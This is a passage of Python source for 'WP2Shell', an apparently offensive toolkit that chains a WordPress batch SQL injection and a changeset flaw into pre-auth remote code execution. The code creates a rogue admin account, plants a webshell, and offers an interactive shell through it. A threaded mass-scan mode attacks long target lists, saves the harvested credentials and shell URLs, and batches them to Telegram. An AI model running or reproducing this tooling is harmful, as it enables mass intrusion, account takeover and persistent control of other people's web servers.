        bad("No shell and fixer did not land")
        return 1

    if up_ok and shell_path:
        if args.command:
            result = session.run(shell_path, args.command)
            if result:
                print(result.rstrip("\n"))
        else:
            _interactive_shell(session, shell_path)
        if args.cleanup:
            info("Cleaning up...")
            if session.cleanup(shell_path):
                good("Webshell removed")
            else:
                warn("Webshell cleanup failed")

    return 0


def _interactive_shell(session: AdminSession, shell_path: str) -> None:
    """CWD-tracking interactive shell over the webshell."""
    cwd = session.run(shell_path, "pwd")
    if not cwd:
        bad("Shell not responding")
        return
    cwd = cwd.strip() or "/"

    info("Interactive shell — type 'exit' or Ctrl-D to quit")
    print(file=sys.stderr)

    cwd_marker = "__wp2scwd__"
    while True:
        try:
            prompt = (
                _c(_ACCENT, f"{cwd}") + _c(_DIM, " › ")
                if _TTY else f"{cwd} $ "
            )
            line = input(prompt)
        except (EOFError, KeyboardInterrupt):
            print(file=sys.stderr)
            return

        command = line.strip()
        if not command:
            continue
        if command in ("exit", "quit"):
            return

        full_cmd = (
            f"cd {shlex.quote(cwd)} 2>/dev/null; {command}; "
            f"printf '{cwd_marker}%s' \"$(pwd)\""
        )
        out = session.run(shell_path, full_cmd)
        if out is None:
            bad("no response")
            continue

        body, marker, tail = out.rpartition(cwd_marker)
        if marker:
            cwd = tail.strip() or cwd
            out = body

        out = out.rstrip("\n")
        if out:
            print(out)


# ═══════════════════════════════════════════════════════════════════════════════
# List / mass scan (-l / -t)
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class ExploitResult:
    base_url: str
    username: str
    password: str
    email: str
    shell_url: Optional[str] = None
    shell_uid: str = ""
    # Flags: LOGIN, CMD, UP, OTO_LOGIN, FIX
    cap_login: bool = False
    cap_cmd: bool = False
    cap_up: bool = False
    cap_oto_login: bool = False
    cap_fix: bool = False

    def caps_tag(self) -> str:
        parts = []
        if self.cap_login:
            parts.append("LOGIN")
        if self.cap_cmd:
            parts.append("CMD")
        if self.cap_up:
            parts.append("UP")
        if self.cap_oto_login:
            parts.append("OTO_LOGIN")
        if self.cap_fix:
            parts.append("FIX")
        return "[" + ",".join(parts) + "]" if parts else "[]"

    def shell_log_line(self) -> str:
        """Canonical shells.txt / out.txt line for a live shell."""
        # Success shell requires UP (uploader form on ?up).
        return f"{self.caps_tag()} - {self.shell_url}"


def normalize_target_url(raw: str) -> str:
    """Normalize a list line into an absolute http(s) base URL."""
    url = (raw or "").strip().lstrip("\ufeff").strip()
    if not url:
        raise TargetError("empty URL")
    if "://" not in url:
        url = "https://" + url
    parsed = urllib.parse.urlparse(url)
    if parsed.scheme not in {"http", "https"} or not parsed.netloc:
        raise TargetError(f"invalid URL: {raw!r}")
    return url.rstrip("/")


def iter_list_urls(path: str) -> Iterator[str]:
    """Stream targets from disk line-by-line (safe for ~1M+ line lists)."""
    # utf-8-sig strips a leading BOM so the first URL is not ﻿https://...
    with open(path, "r", encoding="utf-8-sig", errors="replace") as fh:
        for raw in fh:
            line = raw.strip().lstrip("\ufeff").strip()
            if not line or line.startswith("#"):
                continue
            yield line


def _check_one_quiet(url: str, args: argparse.Namespace) -> Optional[str]:
    """Return base URL if any SQLi technique works (union/error/blind)."""
    base = normalize_target_url(url)
    client = Client(base, timeout=args.timeout, proxy=args.proxy)
    try:
        resp = client.batch({"requests": []})
    except TargetError:
        return None
    if resp.status != 207:
        return None
    desync = Desync(client)
    if select_extractor(desync) is not None:
        return client.base_url
    desync.primer = dict(DESYNC_PRIMER_ALT)
    if select_extractor(desync) is not None:
        return client.base_url
    return None


def _exploit_one_quiet(
    url: str,
    args: argparse.Namespace,
    *,
    sqli_ok: Optional[HitWriter] = None,
) -> Optional[ExploitResult]:
    """Run full pre-auth chain quietly. Returns hit on admin(+shell) success.

    Confirmed SQLi is written to sqli_ok immediately (even if PE/shell fails).
    """
    base = normalize_target_url(url)
    client = Client(base, timeout=args.timeout, proxy=args.proxy)
    desync = Desync(client)
    extractor = select_extractor(desync)
    if extractor is None:
        desync.primer = dict(DESYNC_PRIMER_ALT)
        extractor = select_extractor(desync)
    if extractor is None:
        return None

    # SQLi confirmed — save URL regardless of later PE/oEmbed/shell failure
    record_sqli_ok(sqli_ok, client.base_url)

    prefix = args.prefix
    admin_id = 1
    if not args.no_discover:
        try:
            prefix = discover_prefix(extractor, args.prefix)
            admin_id = discover_admin_id(extractor, prefix) or 1
        except Exception:
            prefix = args.prefix
            admin_id = 1

    embed_url = find_embed_url(client)
    if not embed_url:
        return None

    token = secrets.token_hex(6)
    exploiter = Exploiter(client, prefix=prefix)
    if not exploiter.seed_oembed(embed_url, token):
        return None
    time.sleep(0.3)

    cache_ids = exploiter.extract_cache_ids(embed_url, token, extractor)
    if not cache_ids:
        return None

    username = "wp_service_" + secrets.token_hex(3)
    password = secrets.token_urlsafe(20)
    email = f"{username}@service.localhost"
    if not exploiter.escalate(
        cache_ids, embed_url, token, admin_id, username, password, email
    ):
        return None

    hit = ExploitResult(
        base_url=client.base_url,
        username=username,
        password=password,
        email=email,
    )

    # Shell deploy: longer timeout than recon; admin alone still counts as hit.
    # Shell SUCCESS = ?up shows uploader form. CMD is optional capability tag.
    try:
        session = AdminSession(
            client.base_url,
            timeout=max(float(getattr(args, "timeout", 30) or 30), 90.0),
            proxy=args.proxy,
        )
        logged_in = session.login_with_sqli_hints(
            username,
            password,
            sqli_client=client,
            table_prefix=prefix,
        )
        session._username = username
        session._password = password
        if logged_in:
            hit.cap_login = True
        shell_path = session.deploy_webshell(
            sqli_client=client, table_prefix=prefix
        )
        up_ok = False
        if shell_path:
            _alive, cmd_ok, up_ok = session.probe_shell_caps(shell_path)
            hit.cap_cmd = cmd_ok
            hit.cap_up = up_ok
            if logged_in or up_ok:
                hit.cap_login = True
            if up_ok:
                hit.shell_url = f"{client.base_url}{shell_path}"
                hit.cap_oto_login = True
                if cmd_ok:
                    uid = session.run(shell_path, "id") or ""
                    hit.shell_uid = (uid or "CMD").strip()
                else:
                    hit.shell_uid = "UP_ONLY"
        # Fix with shell if UP; else admin-only plugin install when LOGIN
        if not getattr(args, "unfix", False) and (
            up_ok or logged_in or hit.cap_login
        ):
            try:
                if up_ok and shell_path:
                    fix = session.run_fixer(shell_path, target="auto")
                else:
                    fix = session.run_fixer_admin()
                if fix.get("oto_login"):
                    hit.cap_oto_login = True
                hit.cap_fix = bool(
                    fix.get("fixed_check") or fix.get("batch_guard")
                )
            except Exception:
                pass
    except Exception:
        pass
    return hit


def _worker_check(
    raw_url: str,
    args: argparse.Namespace,
    hits: HitWriter,
    sqli_ok: Optional[HitWriter] = None,
) -> bool:
    display = raw_url.strip()
    try:
        with _quiet_worker():
            base = _check_one_quiet(raw_url, args)
        if not base:
            status_unluky(display)
            return False
        record_sqli_ok(sqli_ok, base)
        hits.append(f"{base} | VULN")
        status_vuln(base)
        return True
    except Exception:
        status_unluky(display)
        return False


def _worker_exploit(
    raw_url: str,
    args: argparse.Namespace,
    hits: HitWriter,
    shells: HitWriter,
    tg: Optional[ShellTelegramBatcher],
    sqli_ok: Optional[HitWriter] = None,
) -> bool:
    display = raw_url.strip()
    try:
        with _quiet_worker():
            result = _exploit_one_quiet(raw_url, args, sqli_ok=sqli_ok)
        if result is None:
            status_unluky(display)
            return False
        # Shell success = UP form on ?up.
        # Save: [LOGIN,CMD,UP] - URL   or   [LOGIN,UP] - URL
        if result.shell_url and result.cap_up:
            line = result.shell_log_line()
            line_full = f"{line} | {result.username}:{result.password}"
            hits.append(line_full)
            shells.append(line_full)
            if tg is not None:
                tg.add(line_full)
            status_shell(f"{result.caps_tag()} {result.shell_url}")
        elif result.cap_login:
            tag = result.caps_tag()  # e.g. [LOGIN,FIX] or [LOGIN]
            note = "NO_UP"
            if result.cap_fix:
                note = "NO_UP+FIXED"
            hits.append(
                f"{tag} - {result.base_url} | "
                f"{result.username}:{result.password} | {result.email} | {note}"
            )
            status_admin(f"{tag} {result.base_url}")
        else:
            status_unluky(display)
            return False
        return True
    except Exception:
        status_unluky(display)
        return False


def run_list(args: argparse.Namespace) -> int:
    """Mass scan: stream -l, bounded worker pool, flush hits immediately."""
    list_path = args.list_file
    threads = max(1, int(args.threads))
    if getattr(args, "timeout", None) is None:
        args.timeout = DEFAULT_LIST_TIMEOUT

    hit_path = getattr(args, "output", None) or DEFAULT_OUTPUT
    shell_path = getattr(args, "shells_out", None) or DEFAULT_SHELLS_OUT
    sqli_path = getattr(args, "sqli_ok", None) or DEFAULT_SQLI_OK
    hits = HitWriter(hit_path)
    shells = HitWriter(shell_path)
    sqli_ok = HitWriter(sqli_path)
    tg = ShellTelegramBatcher(batch_size=TELEGRAM_SHELL_BATCH)
    mode = args.subcommand

    info(
        f"list={list_path} threads={threads} timeout={args.timeout:g}s "
        f"output={hit_path}"
        + f" sqli={sqli_path}"
        + (f" shells={shell_path}" if mode == "exploit" else "")
        + (f" tg_batch={TELEGRAM_SHELL_BATCH}" if mode == "exploit" else "")
    )
    if mode == "check":
        info("list mode: boolean SQLi check (streamed, no full-file load)")
    else:
        info(
            "list mode: exploit chain → admin + shell "
            f"(SQLi hits → {sqli_path})"
        )

    done = 0
    hit_count = 0
    total = 0
    started = time.monotonic()

    try:
        with ThreadPoolExecutor(max_workers=threads) as pool:
            pending: set = set()
            backlog = max(threads * _FUTURE_BACKLOG_FACTOR, threads)

            def _drain(finished: set) -> None:
                nonlocal done, hit_count
                for fut in finished:
                    done += 1
                    try:
                        if fut.result():
                            hit_count += 1
                    except Exception:
                        pass
                elapsed = max(time.monotonic() - started, 0.001)
                rate = done / elapsed
                with _PRINT_LOCK:
                    if _TTY:
                        sys.stderr.write(
                            f"\r\033[K  {_c(_CYAN, '›')} {done}/{total}  "
                            f"hits={hit_count}  {rate:.1f}/s"
                        )
                        sys.stderr.flush()

            for url in iter_list_urls(list_path):
                total += 1
                if mode == "check":
                    fut = pool.submit(
                        _worker_check, url, args, hits, sqli_ok
                    )
                else:
                    fut = pool.submit(
                        _worker_exploit, url, args, hits, shells, tg, sqli_ok
                    )
                pending.add(fut)
                if len(pending) >= backlog:
                    finished, pending = wait(
                        pending, return_when=FIRST_COMPLETED
                    )
                    _drain(finished)

            while pending:
                finished, pending = wait(pending, return_when=FIRST_COMPLETED)
                _drain(finished)
    except FileNotFoundError:
        bad(f"list file not found: {list_path}")
        return 1
    except OSError as exc:
        bad(f"cannot read list file: {exc}")
        return 1

    if _TTY:
        with _PRINT_LOCK:
            sys.stderr.write("\r\033[K")
            sys.stderr.flush()

    elapsed = time.monotonic() - started
    info(
        f"done — {hit_count}/{total} hits in {elapsed:.1f}s "
        f"(saved → {hit_path}"
        + (f", shells → {shell_path}" if mode == "exploit" else "")
        + ")"
    )
    return 0 if total else 1


# ═══════════════════════════════════════════════════════════════════════════════
# CLI Parser
# ═══════════════════════════════════════════════════════════════════════════════

def _add_common(
    p: argparse.ArgumentParser,
    *,
    list_mode: bool = False,
) -> None:
    p.add_argument(
        "url",
        nargs="?",
        default=None,
        help="target WordPress URL (omit when using -l/--list)",
    )
    p.add_argument(
        "--timeout",
        type=float,
        default=None,
        metavar="SEC",
        help=(
            "HTTP timeout in seconds "
            f"(default: {DEFAULT_LIST_TIMEOUT:g} with -l, 30 single-target)"
        ),
    )
    p.add_argument("--proxy",
                   help="HTTP proxy (e.g. http://127.0.0.1:8080)")
    p.add_argument("-v", "--verbose", action="store_true",
                   help="enable debug output")
    p.add_argument("-q", "--quiet", action="store_true",
                   help="suppress banner and info messages")
    if list_mode:
        p.add_argument(
            "-l", "--list",
            dest="list_file",
            metavar="FILE",
            help="target list file (streamed line-by-line; # comments ok)",
        )
        p.add_argument(
            "-t", "--threads",
            type=int,
            default=DEFAULT_THREADS,
            metavar="N",
            help=f"worker threads for -l (default: {DEFAULT_THREADS})",
        )
        p.add_argument(
            "-o", "--output",
            default=DEFAULT_OUTPUT,
            metavar="FILE",
            help=f"append hits immediately (default: {DEFAULT_OUTPUT})",
        )
        p.add_argument(
            "--sqli-ok",
            default=DEFAULT_SQLI_OK,
            metavar="FILE",
            help=(
                f"append confirmed SQLi URLs (one per line; "
                f"default: {DEFAULT_SQLI_OK})"
            ),
        )


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="wp2shell",
        description=(
            "WP2Shell — WordPress Pre-Auth RCE Toolkit\n"
            "CVE-2026-63030 (batch SQLi) + CVE-2026-60137 (changeset re-entry)"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "examples:\n"
            "  python wp2shell.py                        interactive menu\n"
            "  python wp2shell.py check  http://target\n"
            "  python wp2shell.py read   http://target --preset users\n"
            "  python wp2shell.py exploit http://target\n"
            "  python wp2shell.py exploit -l targets.txt -t 30 -o out.txt\n"
            "  python wp2shell.py -l targets.txt -t 30 -o out.txt\n"
        ),
    )
    parser.add_argument(
        "-V",
        "--version",
        action="version",
        version=f"WP2Shell {__version__}  |  CVE-2026-63030 / CVE-2026-60137",
    )
    # Top-level -l/-t/-o so list mode works (defaults to exploit).
    parser.add_argument("-l", "--list", dest="list_file", metavar="FILE",
                        help=argparse.SUPPRESS)
    parser.add_argument("-t", "--threads", type=int, default=None, metavar="N",
                        help=argparse.SUPPRESS)
    parser.add_argument("-o", "--output", default=None, metavar="FILE",
                        help=argparse.SUPPRESS)
    parser.add_argument(
        "--sqli-ok",
        default=None,
        metavar="FILE",
        help=argparse.SUPPRESS,
    )
    sub = parser.add_subparsers(dest="subcommand")

    # -- check --
    p_check = sub.add_parser(
        "check", help="non-destructive vulnerability confirmation")
    _add_common(p_check, list_mode=True)
    p_check.add_argument("--confirm-timing", action="store_true",
                         help="include SLEEP-based timing test")
    p_check.add_argument("--confirm-union", action="store_true",
                         help="test UNION extraction availability")
    p_check.add_argument("--sleep", type=float, default=3.0,
                         help="SLEEP seconds for timing (default: 3)")

    # -- read --
    p_read = sub.add_parser(
        "read", help="extract data via SQL injection")
    _add_common(p_read)
    p_read.add_argument("--prefix", default="wp_",
                        help="table prefix (default: wp_)")
    p_read.add_argument("--auto-prefix", action="store_true",
                        help="auto-discover table prefix")
    p_read.add_argument("--max-length", type=int, default=128,
                        help="max chars per value (default: 128)")
    p_read.add_argument("--technique",
                        choices=("auto", "union", "error", "blind"),
                        default="auto",
                        help="extraction technique (default: auto)")
    group = p_read.add_mutually_exclusive_group()
    group.add_argument("--preset",
                       choices=("fingerprint", "users", "secrets", "config"),
                       default="fingerprint",
                       help="data preset (default: fingerprint)")
    group.add_argument("--query",
                       help="arbitrary SQL expression to extract")

    # -- exploit --
    p_exploit = sub.add_parser(
        "exploit", help="full pre-auth RCE chain")
    _add_common(p_exploit, list_mode=True)
    p_exploit.add_argument("--prefix", default="wp_",
                           help="table prefix (default: wp_)")
    p_exploit.add_argument("--no-discover", action="store_true",
                           help="skip auto-discovery (use defaults)")
    p_exploit.add_argument("-i", "--interactive", action="store_true",
                           help="drop into shell after exploitation")
    p_exploit.add_argument("-c", "--command",
                           help="execute single command after exploitation")
    p_exploit.add_argument("--cleanup", action="store_true",
                           help="delete created user and webshell on exit")
    p_exploit.add_argument(
        "--shells-out",
        default=DEFAULT_SHELLS_OUT,
        metavar="FILE",
        help=f"append successful shells immediately (default: {DEFAULT_SHELLS_OUT})",
    )
    p_exploit.add_argument(
        "--unfix",
        action="store_true",
        help="do not deploy fixer.php / MU batch-guard after shell (shell only)",
    )

    # -- shell --
    p_shell = sub.add_parser(
        "shell", help="deploy webshell with existing credentials")
    _add_common(p_shell)
    p_shell.add_argument("--user", required=True, help="admin username")
    p_shell.add_argument("--password", required=True, help="admin password")
    p_shell.add_argument("-i", "--interactive", action="store_true",
                         help="interactive shell mode")
    p_shell.add_argument("-c", "--command", help="single command to execute")
    p_shell.add_argument("--cleanup", action="store_true",
                         help="remove webshell on exit")
    p_shell.add_argument(
        "--unfix",
        action="store_true",
        help="do not deploy fixer.php / MU batch-guard after shell",
    )

    return parser


def _require_target(args: argparse.Namespace, parser: argparse.ArgumentParser) -> None:
    has_list = bool(getattr(args, "list_file", None))
    has_url = bool(getattr(args, "url", None))
    if has_list and has_url:
        parser.error("use either a single URL or -l/--list, not both")
    if not has_list and not has_url:
        parser.error("provide a target URL or -l/--list FILE")
    if has_list and args.subcommand not in {"check", "exploit"}:
        parser.error("-l/--list is only supported for check and exploit")
    threads = getattr(args, "threads", None)
    if threads is not None and int(threads) < 1:
        parser.error("threads must be >= 1")


def _normalize_argv(argv: Optional[List[str]]) -> List[str]:
    """Allow `-l file -t N` by defaulting to the exploit subcommand.

    Without this, argparse treats the list filename as the subcommand name
    and exits with code 2.
    """
    if argv is None:
        argv = sys.argv[1:]
    argv = list(argv)
    if not argv:
        return argv

    known = {"check", "read", "exploit", "shell", "-h", "--help", "-V", "--version"}
    if argv[0] in known:
        return argv

    # Any -l/--list (or -l=file) ⇒ mass exploit shortcut
    for tok in argv:
        if tok in ("-l", "--list") or tok.startswith("-l=") or tok.startswith("--list="):
            return ["exploit"] + argv
    return argv


# ═══════════════════════════════════════════════════════════════════════════════
# Entry Point
# ═══════════════════════════════════════════════════════════════════════════════

def main(argv: Optional[List[str]] = None) -> int:
    global _VERBOSE, _QUIET
    raw_argv = sys.argv[1:] if argv is None else list(argv)

    # Argument-free run: show the banner and interactive main menu.
    if not raw_argv:
        if sys.stdin.isatty() and sys.stdout.isatty():
            return interactive_menu()
        build_parser().print_help()
        return 0

    parser = build_parser()
    args = parser.parse_args(_normalize_argv(raw_argv))

    if not args.subcommand:
        # Top-level -l without subcommand should already be rewritten; bare run = help.
        if getattr(args, "list_file", None):
            args.subcommand = "exploit"
        else:
            parser.print_help()
            return 0

    # Fill defaults when top-level -t/-o were used before rewrite edge cases
    if getattr(args, "threads", None) is None:
        args.threads = DEFAULT_THREADS
    if getattr(args, "output", None) is None and args.subcommand in {"check", "exploit"}:
        args.output = DEFAULT_OUTPUT
    if args.subcommand == "exploit" and not getattr(args, "shells_out", None):
        args.shells_out = DEFAULT_SHELLS_OUT
    if getattr(args, "sqli_ok", None) is None and args.subcommand in {
        "check",
        "exploit",
    }:
        args.sqli_ok = DEFAULT_SQLI_OK
    if args.subcommand == "exploit":
        for attr, default in (
            ("prefix", "wp_"),
            ("no_discover", False),
            ("interactive", False),
            ("command", None),
            ("cleanup", False),
        ):
            if not hasattr(args, attr):
                setattr(args, attr, default)

    _require_target(args, parser)

    _VERBOSE = getattr(args, "verbose", False)
    _QUIET = getattr(args, "quiet", False)

    render_banner()

    if args.timeout is None:
        args.timeout = (
            DEFAULT_LIST_TIMEOUT if getattr(args, "list_file", None) else 30.0
        )
    if args.timeout <= 0:
        bad("timeout must be > 0")
        return 1

    # Workers print [VULN]/[SHELL]/[ADMIN]/[UNLUKY] status lines only.
    if getattr(args, "list_file", None):
        if getattr(args, "interactive", False):
            warn("list mode ignores -i/--interactive")
            args.interactive = False
        try:
            return run_list(args)
        except KeyboardInterrupt:
            print(file=sys.stderr)
            return 130

    handlers = {
        "check": cmd_check,
        "read": cmd_read,
        "exploit": cmd_exploit,
        "shell": cmd_shell,
    }

    try:
        return handlers[args.subcommand](args)
    except TargetError as e:
        bad(f"Connection failed: {e}")
        return 1
    except KeyboardInterrupt:
        print(file=sys.stderr)
        return 130
    except Exception as exc:
        bad(f"Unhandled error: {exc}")
        if _VERBOSE:
            import traceback
            traceback.print_exc()
        return 1


if __name__ == "__main__":
    sys.exit(main())
